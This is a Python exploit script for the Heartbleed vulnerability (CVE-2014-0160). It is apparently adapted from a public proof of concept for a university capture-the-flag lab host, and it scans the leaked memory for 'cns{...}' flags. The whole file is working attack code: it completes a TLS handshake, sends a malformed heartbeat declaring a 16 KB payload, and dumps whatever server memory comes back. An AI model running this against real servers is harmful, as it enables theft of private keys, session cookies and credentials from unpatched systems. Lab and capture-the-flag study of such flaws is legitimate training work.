#!/usr/bin/env python3
# Modified Heartbleed PoC (CVE-2014-0160) - Python 3 + SNI
# Original: Jared Stafford / Csaba Fitzl
# Modified for cns-test.idlab.uantwerpen.be:50021

import sys
import struct
import socket
import time
import select
import re
from optparse import OptionParser

options = OptionParser(usage='%prog server [options]', description='Test for SSL heartbeat vulnerability (CVE-2014-0160)')
options.add_option('-p', '--port', type='int', default=50021, help='TCP port to test (default: 50021)')
options.add_option('-s', '--sni', type='str', default='legacy.cns.local', help='SNI hostname to send')
options.add_option('--no-sni', action='store_true', default=False, help='Disable SNI extension')

def h2bin(x):
    return bytes.fromhex(x.replace(' ', '').replace('\n', ''))

version = []
version.append(['SSL 3.0', '03 00'])
version.append(['TLS 1.0', '03 01'])
version.append(['TLS 1.1', '03 02'])
version.append(['TLS 1.2', '03 03'])

def p16(n): return struct.pack(">H", n)

def build_sni_ext(hostname):
    if not hostname:
        return b''
    name = hostname.encode()
    entry = p16(len(name) + 3) + b'\x00' + p16(len(name)) + name
    return p16(0x0000) + p16(len(entry)) + entry


def p24(n):
    return struct.pack(">I", n)[1:]

def build_sni_ext(hostname):
    name = hostname.encode()
    entry = p16(len(name) + 3) + b"\x00" + p16(len(name)) + name
    return p16(0x0000) + p16(len(entry)) + entry

def create_hello(ver_str, sni=None):
    ver_bytes = h2bin(ver_str)
    # ClientHello body starting AFTER the version bytes (random + rest)
    base = h2bin('''
    53 43 5b 90 9d 9b 72 0b bc  0c bc 2b 92 a8 48 97 cf
    bd 39 04 cc 16 0a 85 03  90 9f 77 04 33 d4 de 00
    00 66 c0 14 c0 0a c0 22  c0 21 00 39 00 38 00 88
    00 87 c0 0f c0 05 00 35  00 84 c0 12 c0 08 c0 1c
    c0 1b 00 16 00 13 c0 0d  c0 03 00 0a c0 13 c0 09
    c0 1f c0 1e 00 33 00 32  00 9a 00 99 00 45 00 44
    c0 0e c0 04 00 2f 00 96  00 41 c0 11 c0 07 c0 0c
    c0 02 00 05 00 04 00 15  00 12 00 09 00 14 00 11
    00 08 00 06 00 03 00 ff  01 00 00 49 00 0b 00 04
    03 00 01 02 00 0a 00 34  00 32 00 0e 00 0d 00 19
    00 0b 00 0c 00 18 00 09  00 0a 00 16 00 17 00 08
    00 06 00 07 00 14 00 15  00 04 00 05 00 12 00 13
    00 01 00 02 00 03 00 0f  00 10 00 11 00 23 00 00
    00 0f 00 01 01
    ''')

    if sni:
        idx = base.find(b'\x00\x49')
        if idx != -1:
            ext_len = struct.unpack(">H", base[idx:idx + 2])[0]
            ext_data = base[idx + 2:idx + 2 + ext_len]
            rest = base[idx + 2 + ext_len:]
            new_ext_data = ext_data + build_sni_ext(sni)
            base = base[:idx] + p16(len(new_ext_data)) + new_ext_data + rest

    body = ver_bytes + base  # <-- VERSION BYTES RESTORED
    hs = b'\x01' + p24(len(body)) + body
    rec = b'\x16' + ver_bytes + p16(len(hs)) + hs
    return rec

def create_hb(ver_str):
    # Heartbeat request, declared payload length 0x4000, actual payload 1 byte
    hb = h2bin('18 ' + ver_str + ' 00 03 01 40 00')
    # The original create_hb sends: type=0x18, version, record len=3,
    # heartbeat type=1, declared length=0x4000, but NO actual payload byte.
    # That's the classic exploit. Keep it.
    return hb

def hexdump(s):
    for b in range(0, len(s), 16):
        chunk = s[b:b+16]
        hxdat = ' '.join('%02X' % c for c in chunk)
        pdat = ''.join(chr(c) if 32 <= c <= 126 else '.' for c in chunk)
        print('  %04x: %-48s %s' % (b, hxdat, pdat))

def recvall(s, length, timeout=5):
    endtime = time.time() + timeout
    rdata = b''
    remain = length
    while remain > 0:
        rtime = endtime - time.time()
        if rtime < 0:
            return None
        r, w, e = select.select([s], [], [], 5)
        if s in r:
            data = s.recv(remain)
            if not data:
                return None
            rdata += data
            remain -= len(data)
    return rdata

def recvmsg(s):
    hdr = recvall(s, 5)
    if hdr is None:
        print('Unexpected EOF receiving record header - server closed connection')
        return None, None, None
    typ, ver, ln = struct.unpack('>BHH', hdr)
    pay = recvall(s, ln, 10)
    if pay is None:
        print('Unexpected EOF receiving record payload - server closed connection')
        return None, None, None
    print(' ... received message: type = %d, ver = %04x, length = %d' % (typ, ver, len(pay)))
    return typ, ver, pay

def find_flag(data):
    m = re.findall(rb'cns\{[^}]{1,200}\}', data)
    return m

def hit_hb(s, hb):
    s.send(hb)
    while True:
        typ, ver, pay = recvmsg(s)
        if typ is None:
            print('No heartbeat response received, server likely not vulnerable')
            return False

        if typ == 24:
            print('Received heartbeat response:')
            hexdump(pay)
            if len(pay) > 3:
                print('WARNING: server returned more data than it should - server is vulnerable!')
                flags = find_flag(pay)
                if flags:
                    print('\n' + '='*60)
                    for f in set(flags):
                        print('[FLAG]', f.decode(errors='ignore'))
                    print('='*60)
            else:
                print('Server processed malformed heartbeat, but did not return any extra data.')
            return True

        if typ == 21:
            print('Received alert:')
            hexdump(pay)
            print('Server returned error, likely not vulnerable')
            return False

def main():
    opts, args = options.parse_args()
    if len(args) < 1:
        options.print_help()
        return
    host = args[0]
    sni = None if opts.no_sni else opts.sni

    for v in version:
        print('\n=== Trying ' + v[0] + ' ===')
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(15)
        print('Connecting...')
        sys.stdout.flush()
        try:
            s.connect((host, opts.port))
        except Exception as e:
            print('Connect error:', e)
            s.close()
            continue

        print('Sending Client Hello...')
        sys.stdout.flush()
        try:
            s.send(create_hello(v[1], sni=sni))
        except Exception as e:
            print('Send error:', e)
            s.close()
            continue

        print('Waiting for Server Hello...')
        sys.stdout.flush()

        server_done = False
        handshake_ok = True
        while True:
            typ, ver, pay = recvmsg(s)
            if typ is None:
                print('Server closed connection without sending Server Hello.')
                handshake_ok = False
                break
            if typ == 22 and len(pay) > 0 and pay[0] == 0x0E:
                print('[+] ServerHelloDone received')
                server_done = True
                break
            if typ == 21:
                print('[-] Alert during handshake:')
                hexdump(pay)
                handshake_ok = False
                break

        if not handshake_ok or not server_done:
            print('[*] Skipping to next TLS version...')
            s.close()
            continue   # <-- KEY FIX: don't proceed to hit_hb

        print('Sending heartbeat request...')
        sys.stdout.flush()
        try:
            vulnerable = hit_hb(s, create_hb(v[1]))
        except Exception as e:
            print('Heartbeat error:', e)
            vulnerable = False
        s.close()
        if vulnerable:
            break

if __name__ == '__main__':
    main()